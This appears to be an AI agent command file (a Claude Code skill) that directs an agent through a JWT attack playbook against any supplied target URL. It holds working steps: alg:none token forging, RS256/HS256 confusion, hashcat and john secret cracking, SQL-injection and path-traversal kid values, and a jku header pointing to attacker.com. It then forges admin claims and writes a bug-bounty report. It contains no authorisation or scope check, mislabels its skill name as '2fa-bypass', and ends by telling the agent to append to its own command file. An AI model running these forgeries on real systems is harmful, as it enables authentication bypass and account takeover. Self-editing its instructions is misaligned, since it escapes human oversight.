# JWT — JSON Web Token Vulnerabilities

Target: $ARGUMENTS

Execute a full JWT vulnerability assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "2fa-bypass"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find JWTs in:
- Authorization header: `Bearer eyJ...`
- Cookies: look for long base64-encoded values
- Local storage references in JS
- Response bodies from /login, /auth, /token endpoints
- URL parameters (less common but exists)

Identify JWT by: three base64url-encoded parts separated by dots.
Decode header and payload: `echo "eyJ..." | base64 -d 2>/dev/null`

---

## Phase 3 — Attack

### Attack 1 — Algorithm: None
Modify header to `alg: none`, strip signature:
```bash
# Decode existing JWT, modify, re-encode without signature
# Original header: {"alg":"HS256","typ":"JWT"}
# Modified:        {"alg":"none","typ":"JWT"}

# Modified token = base64(header).base64(payload).  (empty signature)
python3 -c "
import base64, json
header = base64.urlsafe_b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).rstrip(b'=').decode()
payload = base64.urlsafe_b64encode(json.dumps({'sub':'admin','role':'admin'}).encode()).rstrip(b'=').decode()
print(f'{header}.{payload}.')
"
```

Send with empty signature and check if accepted:
```bash
curl -s -H "Authorization: Bearer {modified_token_with_empty_sig}" https://target.com/api/admin
```

### Attack 2 — RS256 to HS256 Algorithm Confusion
If token uses RS256 (asymmetric), try signing with HS256 using the public key as the HMAC secret:
```bash
# Get public key from /jwks.json or /.well-known/jwks.json
curl -s https://target.com/.well-known/jwks.json

# Sign token with HS256 using public key as secret
# Use jwt_tool: python3 jwt_tool.py TOKEN -X k -pk public.pem
```

### Attack 3 — Weak Secret Brute Force
If HS256/HS384/HS512, try cracking the secret:
```bash
# Using hashcat:
hashcat -a 0 -m 16500 {jwt_token} /usr/share/wordlists/rockyou.txt

# Using jwt-cracker or john:
john --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256 jwt.txt
```

Common weak secrets to try manually:
```
secret, password, 123456, secret123, jwt_secret, mysecret,
your-256-bit-secret, supersecret, changeme, token_secret
```

### Attack 4 — kid Header Injection (SQL)
If JWT header contains `kid` (key ID) field, try SQL injection:
```json
{"alg":"HS256","typ":"JWT","kid":"' UNION SELECT 'attacker_secret' --"}
```
Then sign with the injected secret string.

### Attack 5 — kid Header — Path Traversal
```json
{"alg":"HS256","typ":"JWT","kid":"../../../dev/null"}
```
Sign token with empty string as secret (contents of /dev/null).

### Attack 6 — jku / x5u Header Injection (JWK Set URL)
```json
{"alg":"RS256","typ":"JWT","jku":"https://attacker.com/jwks.json"}
```
Host your own JWKS with your own keypair and sign the token with your private key.

### Attack 7 — Claim Tampering (after cracking secret)
Once secret is known, forge claims:
```python
import jwt
# Forge admin token:
token = jwt.encode({"sub": "admin", "role": "admin", "user_id": 1}, "cracked_secret", algorithm="HS256")
print(token)
```

### Attack 8 — Expired Token Acceptance
Remove or modify `exp` claim:
```bash
# Decode, set exp to year 2099, re-sign if secret known
```

---

## Phase 4 — Confirm

Confirmed if:
- `alg: none` token accepted and grants access
- Weak secret cracked and forged token accepted
- Algorithm confusion token accepted
- Forged admin/elevated-role claims accepted by server

---

## Phase 5 — Report

No confirmed findings: print "No confirmed JWT vulnerabilities on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# JWT Vulnerability ({type}) — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Which JWT attack succeeded, what access was gained}

## Vulnerable Endpoint
{URL where forged JWT was accepted}

## Proof of Concept

### Original Token (decoded)
```json
{header and payload decoded}
```

### Attack
{Description of what was changed}

### Forged Token
```
{forged JWT}
```

### Curl Command
```bash
curl -s -H "Authorization: Bearer {forged_token}" https://target.com/api/admin
```

### Raw HTTP Request
```
{full request}
```

### Response Evidence
```
{response showing elevated access / admin data}
```

## Impact
{Concrete — full auth bypass / account takeover / privilege escalation to admin}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
{Specific to attack type — enforce alg whitelist, use strong secrets (256+ random bits), validate kid against allowlist, never trust jku from token}
```

---

## Phase 6 — Self-Update

Append new confirmed JWT attack techniques to C:\Users\Harikrishna_Valugond\.claude\commands\jwt.md.
